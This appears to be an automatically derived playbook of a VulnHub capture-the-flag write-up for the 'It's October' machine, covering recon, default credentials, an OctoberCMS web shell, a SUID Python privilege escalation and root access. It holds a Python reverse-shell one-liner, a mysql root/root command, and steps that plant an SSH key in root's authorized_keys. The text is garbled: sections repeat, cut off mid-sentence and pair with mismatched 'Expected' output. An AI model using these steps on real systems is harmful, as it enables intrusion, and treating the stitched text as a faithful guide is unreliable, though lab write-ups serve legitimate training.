# It's October

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-02AE10B47B676BCD`
> Repository: ChrisPritchard/ctf-writeups
> Original path: vulnhub/09-its-october.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/vulnhub/09-its-october.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Nmap revealed: The mysql service didn't allow login remotely. Port 80 showed a brochureware site, with nothing much on it. Port 8080 revealed a site called 'my notes', with a full screen jpeg containing no information. A look at the source revealed a commented out mynote.txt which when browsed to, revealed: This didn't work via the ssh connection (which is wired to use ssh certs only, not username/password). However, a quick dirb on the port 80 website revealed a /backend, which provided a login screen for something called OctoberCMS. The creds worked here :)

## Concept

Nmap revealed: The mysql service didn't allow login remotely. Port 80 showed a brochureware site, with nothing much on it. Port 8080 revealed a site called 'my notes', with a full screen jpeg containing no information. A look at the source revealed a commented out mynote.txt which when browsed to, revealed: This didn't work via the ssh connection (which is wired to use ssh certs only, not username/password). However, a quick dirb on the port 80 website revealed a /backend, which provided a login screen for something called OctoberCMS. The creds worked here :)

## Objective

Reproduce the documented solution for It's October and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Recon
- Enumeration
- Enumeration (command 2)
- Improving my shell

## Tools

nmap, dirb, wget, netcat, python, file

## Phases

### recon: Recon

Nmap revealed: The mysql service didn't allow login remotely. Port 80 showed a brochureware site, with nothing much on it. Port 8080 revealed a site called 'my notes', with a full screen jpeg containing no information. A look at the source revealed a commented out mynote.txt which when browsed to, revealed: This didn't work via the ssh connection (which is wired to use ssh certs only, not username/password). However, a quick dirb on the port 80 website revealed a /backend, which provided a login

**Expected:** PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
3306/tcp open  mysql
8080/tcp open  http-proxy
...
user 		- admin
password 	- adminadmin2

### enumeration: Enumeration

Browsing around I found a /armour user and home folder with nothing in it. Not much else. I decided to browse the octobercms folders and found a /config/database.php file, which revealed the local mysql instance had a nice root/root username/password on it. A quick look at the tables revealed little that stood out (since p0wny is not interactive I couldn't open the mysql cli - instead I had to execute on the same line: mysql -u root -proot -e "select TABLE_SCHEMA, table_name from information_sch

```bash
/usr/bin/newgrp
/usr/bin/su
/usr/bin/python3.7m
/usr/bin/passwd
/usr/bin/chfn
/usr/bin/chsh
/usr/bin/mount
/usr/bin/umount
/usr/bin/python3.7
/usr/bin/gpasswd
```

**Expected:** revealed the local mysql instance had a nice root/root username/password on it.

### enumeration: Enumeration (command 2)

Browsing around I found a /armour user and home folder with nothing in it. Not much else. I decided to browse the octobercms folders and found a /config/database.php file, which revealed the local mysql instance had a nice root/root username/password on it. A quick look at the tables revealed little that stood out (since p0wny is not interactive I couldn't open the mysql cli - instead I had to execute on the same line: mysql -u root -proot -e "select TABLE_SCHEMA, table_name from information_sch

Documented artifact:
lrwxrwxrwx 1 root root       9 Mar 26  2019 /usr/bin/python3 -> python3.7
-rwsr-xr-x 2 root root 4877888 Dec 20 13:18 /usr/bin/python3.7
-rwsr-xr-x 2 root root 4877888 Dec 20 13:18 /usr/bin/python3.7m
lrwxrwxrwx 1 root root      10 Mar 26  2019 /usr/bin/python3m -> python3.7m

**Expected:** revealed the local mysql instance had a nice root/root username/password on it.

### exploitation: Improving my shell

The problem was that python3.7 -c "import os; os.system('whoami')" returned www-data still. I thought that what this meant was that python drops priveleges with the -c command. This is not true, but I didn't discover that until later. What I thought I needed was to open python interactively, and my p0wny shell wouldn't let me do that. So how to upgrade? nc wasn't there, neither was /dev/tcp. However, I had python obviously, so I used a oneliner from here: http://pentestmonkey.net/cheat-sheet/she

```bash
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{target_ip}",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

**Expected:** returned www-data still.

### analysis: SSH and Victory

Interactively, I still got dropped privileges from os.system. However, regular python stuff worked fine. To test, I used: Browsing to that folder with p0wny shell, I could see the file was created and contained my content. Ok, great! I'm root! After I finished the whole VM I came back and tested using the p0wny shell without my upgraded reverse shell whether this worked: /usr/bin/python3.7 -c "fn = open('/home/armour/test2.txt', 'w'); fn.write('test'); fn.close();". It worked fine, so the upgrad

```text
>>> fn = open("/home/armour/test.txt", "w");
fn = open("/home/armour/test.txt", "w");
>>> fn.write("hello world");
fn.write("hello world");
11
>>> fn.close();
fn.close();
```

**Expected:** >>> import os;
>>> os.listdir("/root");
['.bash_history', '.config', '.htaccess', 'proof.txt', '.bashrc', '.viminfo', '.wget-hsts', '.mysql_history', '.profile', '.python_history', '.gnupg', '.vim', '.ssh']
>>>
...
>>> os.listdir("/root/.ssh");
['authorized_keys']
>>> fn = open("/root/.ssh/authorized_keys", "r");
>>> text = fn.read();
>>> fn.close();
>>> print(text);
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDh8yJoDAF1hceV9ogf+lsz4AJ+xeSYF8zf4qPbxboWITAwlIxAllAZuhKxEPdkRl66GV2r3mgk7mfSgjqoFPUYuYJBFACq65FYx91bpnDMEiGIEoK+gu8SIi3cQbtWAvMCSKNQGXIPdmYttB+A83vsUMV9X8runDqKpTbEi6HM9G740euAUsDNDmUR5EaCK2ze+x9D6pB2044ui+5wb6HBj5ZF+eEV9Gt66nGOHmuvsuqSqHVGIqGmk0lIBoCDzfWticp/bkesx96nbqTB9VvdvsaGdOx34gAhYlu4y6zHkF9MKuiscAH4dks7SaFkneMTC8rGF8XuLOa5RmJPg/zj root@AI

>>> n = open("/root/.ssh/authorized_keys", "a");    
>>> n.write("ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC3EHHpGN4HnZmiGLbSoMeLpQorgqFvCb9LXCv4XXK/PtvJ6PNmk0S8tCO7iaL1WOTbj8Wc/g4cbNmAi3X5Sk41pu9McZcX+8KLN4md9LOVvPTPT3e6jmKOfAAdd0YdLoTVNSKUyOKe0RjvAaGfvQ5ciqGF1nB33qW72JJ07ZEq5PdwI41lndQaKyn+acD1xJXlDRhj0ngsESSdBzGrDaPrWkYtbsROtU76Lgg7UrEDivJ7suGb01l9N0tE8Ooxu3OI1e9CwlKolydfvqJkdVk6K/i2Ox73nDO+zXe5THSqsXzVvoBwKy2VuDe/B6BNBqTGpy14WJl5tHlqAP

### analysis: SSH and Victory (command 2)

Interactively, I still got dropped privileges from os.system. However, regular python stuff worked fine. To test, I used: Browsing to that folder with p0wny shell, I could see the file was created and contained my content. Ok, great! I'm root! After I finished the whole VM I came back and tested using the p0wny shell without my upgraded reverse shell whether this worked: /usr/bin/python3.7 -c "fn = open('/home/armour/test2.txt', 'w'); fn.write('test'); fn.close();". It worked fine, so the upgrad

```bash
ssh root@{target_ip}
The authenticity of host '{target_ip} ({target_ip})' can't be established.
ECDSA key fingerprint is SHA256:DYZkjGYMu99f1Ml7F6XHJ+4Oh/GISu41/GP0Y+yMgpg.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '{target_ip}' (ECDSA) to the list of known hosts.
   ##############################################################################################
   #                                      Armour Infosec                                        #
   #                         --------- www.armourinfosec.com ------------                       #
   #                                    It's October                                            #
   #                               Designed By  :- Akanksha Sachin Verma                        #
   #                               Twitter      :- @akankshavermasv                             #
   ##############################################################################################

                                       IP:\4
                                       Hostname: \n

Debian GNU/Linux 10
Linux october 4.19.0-8-amd64 #1 SMP Debian 4.19.98-1 (2020-01-26) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Fri Mar 27 10:53:25 2020 from {target_ip}
root@october:~#
```

**Expected:** >>> import os;
>>> os.listdir("/root");
['.bash_history', '.config', '.htaccess', 'proof.txt', '.bashrc', '.viminfo', '.wget-hsts', '.mysql_history', '.profile', '.python_history', '.gnupg', '.vim', '.ssh']
>>>
...
>>> os.listdir("/root/.ssh");
['authorized_keys']
>>> fn = open("/root/.ssh/authorized_keys", "r");
>>> text = fn.read();
>>> fn.close();
>>> print(text);
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDh8yJoDAF1hceV9ogf+lsz4AJ+xeSYF8zf4qPbxboWITAwlIxAllAZuhKxEPdkRl66GV2r3mgk7mfSgjqoFPUYuYJBFACq65FYx91bpnDMEiGIEoK+gu8SIi3cQbtWAvMCSKNQGXIPdmYttB+A83vsUMV9X8runDqKpTbEi6HM9G740euAUsDNDmUR5EaCK2ze+x9D6pB2044ui+5wb6HBj5ZF+eEV9Gt66nGOHmuvsuqSqHVGIqGmk0lIBoCDzfWticp/bkesx96nbqTB9VvdvsaGdOx34gAhYlu4y6zHkF9MKuiscAH4dks7SaFkneMTC8rGF8XuLOa5RmJPg/zj root@AI

>>> n = open("/root/.ssh/authorized_keys", "a");    
>>> n.write("ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC3EHHpGN4HnZmiGLbSoMeLpQorgqFvCb9LXCv4XXK/PtvJ6PNmk0S8tCO7iaL1WOTbj8Wc/g4cbNmAi3X5Sk41pu9McZcX+8KLN4md9LOVvPTPT3e6jmKOfAAdd0YdLoTVNSKUyOKe0RjvAaGfvQ5ciqGF1nB33qW72JJ07ZEq5PdwI41lndQaKyn+acD1xJXlDRhj0ngsESSdBzGrDaPrWkYtbsROtU76Lgg7UrEDivJ7suGb01l9N0tE8Ooxu3OI1e9CwlKolydfvqJkdVk6K/i2Ox73nDO+zXe5THSqsXzVvoBwKy2VuDe/B6BNBqTGpy14WJl5tHlqAP

### analysis: SSH and Victory (command 3)

Interactively, I still got dropped privileges from os.system. However, regular python stuff worked fine. To test, I used: Browsing to that folder with p0wny shell, I could see the file was created and contained my content. Ok, great! I'm root! After I finished the whole VM I came back and tested using the p0wny shell without my upgraded reverse shell whether this worked: /usr/bin/python3.7 -c "fn = open('/home/armour/test2.txt', 'w'); fn.write('test'); fn.close();". It worked fine, so the upgrad

Documented artifact:
root@october:~# cat proof.txt 
Best of Luck
$2y$12$EUztpmoFH8LjEzUBVyNKw.9AKf37uZWPxJp.A3eop2ff0LbLYZrFq
root@october:~#

**Expected:** >>> import os;
>>> os.listdir("/root");
['.bash_history', '.config', '.htaccess', 'proof.txt', '.bashrc', '.viminfo', '.wget-hsts', '.mysql_history', '.profile', '.python_history', '.gnupg', '.vim', '.ssh']
>>>
...
>>> os.listdir("/root/.ssh");
['authorized_keys']
>>> fn = open("/root/.ssh/authorized_keys", "r");
>>> text = fn.read();
>>> fn.close();
>>> print(text);
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDh8yJoDAF1hceV9ogf+lsz4AJ+xeSYF8zf4qPbxboWITAwlIxAllAZuhKxEPdkRl66GV2r3mgk7mfSgjqoFPUYuYJBFACq65FYx91bpnDMEiGIEoK+gu8SIi3cQbtWAvMCSKNQGXIPdmYttB+A83vsUMV9X8runDqKpTbEi6HM9G740euAUsDNDmUR5EaCK2ze+x9D6pB2044ui+5wb6HBj5ZF+eEV9Gt66nGOHmuvsuqSqHVGIqGmk0lIBoCDzfWticp/bkesx96nbqTB9VvdvsaGdOx34gAhYlu4y6zHkF9MKuiscAH4dks7SaFkneMTC8rGF8XuLOa5RmJPg/zj root@AI

>>> n = open("/root/.ssh/authorized_keys", "a");    
>>> n.write("ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC3EHHpGN4HnZmiGLbSoMeLpQorgqFvCb9LXCv4XXK/PtvJ6PNmk0S8tCO7iaL1WOTbj8Wc/g4cbNmAi3X5Sk41pu9McZcX+8KLN4md9LOVvPTPT3e6jmKOfAAdd0YdLoTVNSKUyOKe0RjvAaGfvQ5ciqGF1nB33qW72JJ07ZEq5PdwI41lndQaKyn+acD1xJXlDRhj0ngsESSdBzGrDaPrWkYtbsROtU76Lgg7UrEDivJ7suGb01l9N0tE8Ooxu3OI1e9CwlKolydfvqJkdVk6K/i2Ox73nDO+zXe5THSqsXzVvoBwKy2VuDe/B6BNBqTGpy14WJl5tHlqAP

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `vulnhub/09-its-october.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/vulnhub/09-its-october.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
